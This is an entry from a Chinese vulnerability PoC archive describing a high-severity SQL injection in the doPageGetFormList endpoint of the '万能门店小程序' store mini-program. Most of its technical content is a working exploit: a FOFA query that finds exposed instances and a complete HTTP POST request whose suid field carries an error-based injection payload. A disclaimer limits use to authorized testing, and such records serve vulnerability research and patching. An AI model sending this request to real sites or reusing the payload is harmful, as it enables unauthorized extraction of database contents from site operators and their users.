---
title: 万能门店小程序doPageGetFormList存在sql注入漏洞
cve: ''
severity: 高危
type: SQL注入
vendor: ''
product: 万能门店小程序
published: '2024-11-22'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8495.html
biupoc_url: https://poc.biu.life/ti/T9wXNzUANsj_b0t3xCGbxZo-TBeE7F1W8sTQspv53VvnUGeqPC4Ub717lxkVAMAbZb0ASNidHFdsusRCxcuSNKwkxWUgL3rPVHztW3RdQSOCBAtdtl4
references:
- https://github.com/ywe525/POC-2025/blob/main/%E4%B8%87%E8%83%BD%E9%97%A8%E5%BA%97%E5%B0%8F%E7%A8%8B%E5%BA%8F/%E4%B8%87%E8%83%BD%E9%97%A8%E5%BA%97%E5%B0%8F%E7%A8%8B%E5%BA%8FdoPageGetFormList%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8495.html
- https://cn-sec.com/archives/3434398.html
- https://cn-sec.com/archives/3473233.html
- https://cn-sec.com/archives/3425031.html
- https://www.wlaqsys.com/archives/13034
- https://axsec.blog.csdn.net/article/details/144020369
---

# 万能门店小程序doPageGetFormList存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/T9wXNzUANsj_b0t3xCGbxZo-TBeE7F1W8sTQspv53VvnUGeqPC4Ub717lxkVAMAbZb0ASNidHFdsusRCxcuSNKwkxWUgL3rPVHztW3RdQSOCBAtdtl4) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：SQL注入
- **影响产品**：万能门店小程序
- **收录日期**：2024-11-22
- **PoC 状态**：Public

## 描述

万能门店小程序DIY建站无限独立版非微擎应用，独立版是基于国内很火的ThinkPHP5框架开发的，适用于各行各业小程序、企业门店小程序，万能门店小程序doPageGetFormList存在sql注入漏洞，攻击者可利用此漏洞获取数据库敏感信息。

## PoC

```http
# 万能门店小程序doPageGetFormList存在sql注入漏洞



万能门店小程序DIY建站无限独立版非微擎应用，独立版是基于国内很火的ThinkPHP5框架开发的，适用于各行各业小程序、企业门店小程序，万能门店小程序doPageGetFormList存在sql注入漏洞



## fofa



```javascript

"/comhome/cases/index.html" 

```



## poc



```javascript

POST /api/wxapps/doPageGetFormList HTTP/1.1

Host:

Content-Type: application/x-www-form-urlencoded

User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36



suid='AND GTID_SUBSET(CONCAT((SELECT(md5(123456)))),3119)-- bdmV

```
```

独立文件：[`pocs/2024/2024_万能门店小程序dopagegetformlist存在sql注入漏洞.http`](../../pocs/2024/2024_万能门店小程序dopagegetformlist存在sql注入漏洞.http)


## 参考链接

- https://github.com/ywe525/POC-2025/blob/main/%E4%B8%87%E8%83%BD%E9%97%A8%E5%BA%97%E5%B0%8F%E7%A8%8B%E5%BA%8F/%E4%B8%87%E8%83%BD%E9%97%A8%E5%BA%97%E5%B0%8F%E7%A8%8B%E5%BA%8FdoPageGetFormList%E5%AD%98%E5%9C%A8sql%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
- https://www.ddpoc.com/DVB-2024-8495.html
- https://cn-sec.com/archives/3434398.html
- https://cn-sec.com/archives/3473233.html
- https://cn-sec.com/archives/3425031.html
- https://www.wlaqsys.com/archives/13034
- https://axsec.blog.csdn.net/article/details/144020369
